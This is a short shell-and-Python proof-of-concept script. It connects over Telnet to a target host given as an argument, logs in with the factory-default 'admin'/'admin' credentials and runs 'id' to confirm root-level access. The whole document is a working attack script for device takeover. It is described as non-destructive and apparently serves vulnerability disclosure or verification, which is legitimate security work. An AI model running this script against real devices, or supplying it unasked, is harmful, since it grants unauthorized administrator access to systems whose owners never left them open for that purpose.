#!/bin/sh
# Usage: ./poc.sh <host> [port]
# Non-destructive proof: logs in with the factory-default administrator
# credentials over Telnet and runs "id". Expected output contains
# "uid=0(admin) gid=0(root)".
HOST=${1:?usage: $0 <host> [port]}
PORT=${2:-23}
python3 - "$HOST" "$PORT" <<'PY'
import socket, sys, time

host, port = sys.argv[1], int(sys.argv[2])
s = socket.create_connection((host, port), timeout=8)
s.settimeout(3)

def recv():
    time.sleep(0.8)
    out = b""
    try:
        while True:
            data = s.recv(4096)
            if not data:
                break
            out += data
    except Exception:
        pass
    return out

print(recv().decode("latin1", "replace"))
for line in (b"admin\n", b"admin\n", b"id\n"):
    s.sendall(line)
    print(recv().decode("latin1", "replace"))
s.close()
PY
